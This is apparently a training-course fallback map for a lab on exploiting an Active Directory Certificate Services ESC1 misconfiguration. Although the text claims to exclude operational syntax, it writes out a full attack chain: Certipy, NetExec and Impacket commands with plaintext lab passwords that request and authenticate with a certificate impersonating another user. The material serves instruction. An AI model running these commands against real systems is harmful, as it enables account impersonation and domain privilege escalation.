---
id: M10-FALLBACK-OUTPUT-MAP
title: M10 Fallback Output Map
type: demonstration-asset
status: validated
version: "1.0.0"
owner: TCOD
audience: [cadre]
export: exclude
last_reviewed: 2026-09-22
tags: [fallback, output-map, active-directory, ad-cs, esc1]
module: M10
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-09-22
---

# M10 Fallback Output Map

Use this map when live LAB-03 execution is unavailable, fragile, or unsuitable during delivery. The fallback preserves the learning outcome without publishing operational syntax or reusable authentication material.

## ESC1 Fallback Sequence

| Command                                                                                                                                                                                                                                                                                                                                             | Sanitized evidence category                                                                   | Expected student interpretation                                                                     |
| --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------- |
| `certipy-ad find -u m10.certuser@lospollos.local -p 'P@ssw0rd123!' -target 10.10.10.10 -vulnerable` ; find SID: `nxc ldap 10.10.10.10 -d lospollos.local -u w.white -p "Password1" --get-sid`; find RID `impacket-samrdump lospollos.local/m10.certuser:'P@ssw0rd123!'@10.10.10.10`                                                                 | Output showing the requester context as `m10.certuser`                                        | The requester is the account performing the certificate workflow and is not the requested identity  |
| `certipy-ad req \<br>  -u m10.certuser@lospollos.local \<br>  -p 'P@ssw0rd123!' \<br>  -dc-ip 10.10.10.10 \<br>  -target 10.10.10.10 \<br>  -ca lospollos-HERMANOS-DC-CA \<br>  -template CODEC-M10-UserAuth \<br>  -upn g.fring@lospollos.local \<br>  -sid S-1-5-21-2146669661-3929778639-2536249391-1103 \<br>  -dynamic-endpoint \<br>  -debug` | Certificate-request result category showing success, pending, denied, or supported failure    | The CA/template decision determines whether new identity material is issued                         |
| `certipy-ad auth -pfx g.fring.pfx -dc-ip 10.10.10.10 `                                                                                                                                                                                                                                                                                              | Authentication-result category showing the represented identity context or controlled failure | The issued material can represent the requested identity if the workflow succeeds                   |


## Supported Failure Interpretation

A failure can still satisfy the lesson if students can explain:

- which prerequisite failed;
- whether the failure came from account, template, CA, mapping, hardening, or connectivity state;
- what evidence supports the interpretation;
- why weakening the lab is not authorized; and
- where the module stops.

## Part 2 Fallback

For the patch-state briefing, use advisory excerpts or instructor-prepared summaries only. Do not use public PoC repositories or exploit traces.

Required interpretation fields:

| Field | Expected student answer |
|---|---|
| Case | CVE or public name |
| Component | Product, service, protocol, or feature |
| Exposure | Network, local, physical, authenticated, unauthenticated, or unclear |
| Prerequisite | Version, role, service state, hardening state, mapping state, or access condition |
| Impact | RCE, EoP, DoS, bypass, spoofing, information disclosure, or other |
| Patch or mitigation | Update, enforcement, policy, configuration, service control, or compensating control |
| Safe evidence | Advisory review, version check, configuration review, event/log review, or instructor observation |
| Boundary | Reference only, briefing only, optional triage, or excluded |

## Prohibited Fallback Material

Do not use fallback material that includes:

- private keys;
- PFX contents;
- raw certificate blobs;
- reusable tokens or tickets;
- hashes or credentials;
- public exploit code;
- exploit command lines;
- relay/coercion sequences;
- persistence logic; or
- pivoting/tunneling workflow.
